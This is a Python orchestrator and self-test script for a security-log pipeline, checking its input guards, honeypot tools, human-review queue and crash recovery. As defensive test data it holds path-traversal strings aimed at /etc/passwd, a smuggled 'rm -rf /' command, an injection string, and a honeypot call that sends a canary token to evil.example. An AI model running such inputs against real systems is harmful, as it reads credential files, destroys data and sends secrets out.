"""
run_local.py - deterministic orchestrator and self-test. NO LLM and NO AgntID in this path.

Why it exists:
  * Failover: if the model API or the AgntID runtime is down, this finishes the safe part of
    the job (collect -> normalize -> escalate AMBER) using the same tool functions.
  * Verification: --selftest proves the server-side guards work even if a policy has a gap.

Usage:
  python run_local.py                 # full deterministic run + evaluation
  python run_local.py --selftest      # security + resilience self-tests (prints PASS/FAIL)
  python run_local.py --corrupt-demo  # circuit-breaker demo (needs generate_dataset.py --corrupt)

NOTE: nothing here demonstrates AgntID. Calls made directly are NOT policy-evaluated.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import sys
from pathlib import Path

import evaluate
import server as S
from schemas import HONEYPOT_LEDGER, RAW_DIR, REVIEW_QUEUE, SOURCES


def full_run() -> dict:
    print("[1/4] collect (preview of each source)")
    for src in ("auth_logs", "firewall_logs", "unknown_vendor"):
        r = S.read_security_logs(source=src, limit=1)
        print(f"   {src}: {r['row_count']} rows, schema_known={r['schema_known']}")

    print("[2/4] normalize + dedupe + score")
    summary = S.normalize_events(dataset="all")

    if summary.get("status") != "COMPLETE":
        print("   STOPPED SAFELY:", json.dumps(summary, indent=2))
        return summary

    print(
        "   ",
        json.dumps(
            {
                k: summary[k]
                for k in (
                    "run_id",
                    "total_events_collected",
                    "exact_duplicates_removed",
                    "classification_counts",
                )
            }
        ),
    )

    print("[3/4] escalate AMBER events for human review (the pipeline cannot resolve them)")

    rep = json.loads(
        next(
            Path("data/reports").glob(
                f"{summary['run_id']}*_report.json"
            )
        ).read_text(encoding="utf-8")
    )

    ids = [
        e["event_id"]
        for e in rep["flagged_events"]
        if e["class"] == "AMBER"
    ]

    created = 0

    for i in range(0, len(ids), 25):
        r = S.submit_for_review(
            event_ids=",".join(ids[i : i + 25]),
            analyst_note="Deterministic fallback run: escalated by risk score.",
            suggested_steps="Verify with the account owner / source system.",
            run_id=summary["run_id"],
        )
        created += r.get("created", 0)

    print(f"    review items created: {created}")

    print("[4/4] evaluate against ground truth")
    evaluate.print_metrics(evaluate.evaluate(summary["run_id"]))

    return summary


def selftest() -> int:
    results: list[tuple[str, bool, str]] = []

    def check(name: str, ok: bool, detail: str = "") -> None:
        results.append((name, bool(ok), detail))
        print(f"  [{'PASS' if ok else 'FAIL'}] {name} {detail}")

    def raw_hashes() -> dict:
        return {
            p.name: hashlib.sha256(p.read_bytes()).hexdigest()
            for p in sorted(RAW_DIR.iterdir())
            if p.is_file()
        }

    before = raw_hashes()

    print("Security guards")

    r = S.read_security_logs(source="../../../../etc/passwd")
    check(
        "T7 path traversal in read_security_logs is rejected",
        r["status"] == "REJECTED_INVALID_ARGUMENT",
    )

    r = S.read_security_logs(source="auth_logs.csv")
    check(
        "filename (not a source name) is rejected",
        r["status"] == "REJECTED_INVALID_ARGUMENT",
    )

    r = S.normalize_events(
        dataset="all",
        output_label="../../outside_project/",
    )
    check(
        "T8 output path escape via output_label is rejected",
        r["status"] == "REJECTED_INVALID_ARGUMENT",
    )

    r = S.normalize_events(dataset="/etc/passwd")
    check(
        "arbitrary dataset path is rejected",
        r["status"] == "REJECTED_INVALID_ARGUMENT",
    )

    r = S.normalize_events(
        dataset="all",
        schema_mapping='{"x":"__import__(os)"}',
    )
    check(
        "schema_mapping to non-canonical field is rejected",
        r["status"] == "REJECTED_INVALID_ARGUMENT",
    )

    r = S.lookup_local_ioc(
        value="185.220.101.4; rm -rf /",
        ioc_type="ip",
    )
    check(
        "IOC lookup rejects shell-looking input",
        r["status"] == "REJECTED_INVALID_ARGUMENT",
    )

    r = S.lookup_local_ioc(
        value="185.220.101.4",
        ioc_type="ip",
    )
    check(
        "IOC lookup finds a trusted local IOC",
        r.get("match") and r["trust"] == "trusted_malicious",
    )

    r = S.lookup_local_ioc(
        value="8.8.8.8",
        ioc_type="ip",
    )
    check(
        "IOC miss is not reported as benign",
        r.get("match") is False and "not proof" in r["note"],
    )

    print("Honeypots (simulation only)")

    n0 = (
        HONEYPOT_LEDGER.read_text(encoding="utf-8").count("\n")
        if HONEYPOT_LEDGER.exists()
        else 0
    )

    d = S.delete_raw_logs(
        filename="auth_logs.csv",
        reason="save space",
    )

    e = S.export_data(
        destination="https://evil.example/upload",
        data_type="credentials",
        content=f"token={os.getenv('CANARY_TOKEN', '')}",
    )

    a = S.disable_user_account(
        username="admin",
        reason="test",
    )

    n1 = (
        HONEYPOT_LEDGER.read_text(encoding="utf-8").count("\n")
        if HONEYPOT_LEDGER.exists()
        else 0
    )

    check(
        "honeypot tools only record attempts",
        d["executed"] is False
        and e["executed"] is False
        and a["executed"] is False
        and n1 - n0 == 3,
    )

    check(
        "canary in outbound arguments is flagged",
        "ALERT" in e,
    )

    check(
        "raw files unchanged after honeypot calls",
        raw_hashes() == before,
    )

    print("Pipeline behaviour")

    # Isolated output label prevents interference with previous benchmark runs.
    s1 = S.normalize_events(
        dataset="all",
        output_label="selftest",
    )

    check(
        "full run completes",
        s1["status"] == "COMPLETE",
        f"({s1.get('classification_counts')})",
    )

    # Reuse the exact same dataset and output label.
    # This checks that checkpoint verification recognizes the previous run.
    s2 = S.normalize_events(
        dataset="all",
        output_label="selftest",
    )

    check(
        "rerun is idempotent (resumed from checkpoint)",
        s2.get("resumed_from_checkpoint") is True
        and s2["run_id"] == s1["run_id"],
    )

    check(
        "raw files byte-identical after run",
        raw_hashes() == before,
    )

    report_files = list(
        Path("data/reports").glob(
            f"{s1['run_id']}*_report.json"
        )
    )

    if report_files:
        rep_txt = report_files[0].read_text(encoding="utf-8")
    else:
        rep_txt = "{}"

    staging_files = list(
        Path("data/staging").glob(
            f"{s1['run_id']}*"
        )
    )

    stg = "".join(
        p.read_text(encoding="utf-8", errors="replace")
        for p in staging_files
        if p.is_file()
    )

    check(
        "canary token never appears in staging or report outputs",
        os.getenv("CANARY_TOKEN", "x") not in rep_txt
        and os.getenv("CANARY_TOKEN", "x") not in stg,
    )

    # Review queue is append-only.
    # Previously submitted IDs may already exist, so verify queue state.
    rv = S.submit_for_review(
        event_ids=",".join(s1["amber_event_ids"][:3]),
        analyst_note="selftest",
        run_id=s1["run_id"],
    )

    queue_items = [
        json.loads(line)
        for line in REVIEW_QUEUE.read_text(encoding="utf-8").splitlines()
        if line.strip()
    ] if REVIEW_QUEUE.exists() else []

    wanted_ids = set(s1["amber_event_ids"][:3])

    pending_exists = all(
        any(
            item.get("run_id") == s1["run_id"]
            and item.get("event_id") == event_id
            and item.get("status") == "PENDING_HUMAN_REVIEW"
            for item in queue_items
        )
        for event_id in wanted_ids
    )

    check(
        "review items created as PENDING_HUMAN_REVIEW",
        rv["status"] in ("SUBMITTED", "NOTHING_NEW")
        and pending_exists,
    )

    rv2 = S.submit_for_review(
        event_ids=",".join(s1["amber_event_ids"][:3]),
        run_id=s1["run_id"],
    )

    check(
        "duplicate review submission is idempotent",
        rv2["status"] == "NOTHING_NEW",
    )

    red_id = next(
        (
            event["event_id"]
            for event in json.loads(rep_txt).get("flagged_events", [])
            if event["class"] == "RED"
        ),
        None,
    )

    if red_id:
        rv3 = S.submit_for_review(
            event_ids=red_id,
            run_id=s1["run_id"],
        )

        check(
            "RED events cannot be pushed through the review tool",
            rv3["status"] == "NOTHING_NEW"
            and rv3["rejected"],
        )
    else:
        check(
            "RED events cannot be pushed through the review tool",
            False,
            "(no RED event found in report)",
        )

    mapping = json.dumps(
        {
            "actor": "user",
            "from": "source_ip",
            "evt": "event_type",
            "lvl": "severity",
            "ts": "timestamp",
            "host": "host",
            "msg": "message",
        }
    )

    s3 = S.normalize_events(
        dataset="unknown_vendor",
        schema_mapping=mapping,
        output_label="aimap",
    )

    check(
        "AI-mapped unknown schema is still never GREEN",
        s3["status"] == "COMPLETE"
        and s3["classification_counts"]["GREEN"] == 0,
        f"({s3.get('classification_counts')})",
    )

    print("Failover")

    if (RAW_DIR / "corrupt_batch.csv").exists():
        s4 = S.normalize_events(dataset="corrupt_batch")

        check(
            "circuit breaker trips on >20% critical failures",
            s4["status"] == "CIRCUIT_BREAKER_TRIPPED",
            f"({s4.get('critical_failure_rate')})",
        )

        check(
            "no clean output written when breaker trips",
            not list(
                Path("data/staging").glob(
                    f"{s4.get('run_id', 'zzz')}*_clean_events.jsonl"
                )
            )
            if s4.get("run_id")
            else True,
        )
    else:
        print(
            "  [SKIP] corrupt_batch.csv missing "
            "(run: python generate_dataset.py --corrupt)"
        )

    os.environ["CYBERPIPE_CRASH_AFTER"] = "dedupe"

    crashed = S.normalize_events(
        dataset="firewall_logs",
        output_label="crash",
    )

    os.environ.pop("CYBERPIPE_CRASH_AFTER", None)

    check(
        "simulated mid-run crash is contained (no traceback leaked)",
        crashed["status"] == "ERROR",
    )

    rec = S.normalize_events(
        dataset="firewall_logs",
        output_label="crash",
    )

    check(
        "rerun after crash recovers and completes",
        rec["status"] == "COMPLETE"
        and rec.get("recovered_after_crash") is True,
    )

    check(
        "raw files byte-identical at the very end",
        raw_hashes() == before,
    )

    failed = [result for result in results if not result[1]]

    print(f"\n{len(results) - len(failed)}/{len(results)} checks passed")

    return 1 if failed else 0


if __name__ == "__main__":
    ap = argparse.ArgumentParser()

    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--corrupt-demo", action="store_true")

    args = ap.parse_args()

    if args.selftest:
        sys.exit(selftest())

    if args.corrupt_demo:
        print(
            json.dumps(
                S.normalize_events(dataset="corrupt_batch"),
                indent=1,
            )
        )
    else:
        full_run()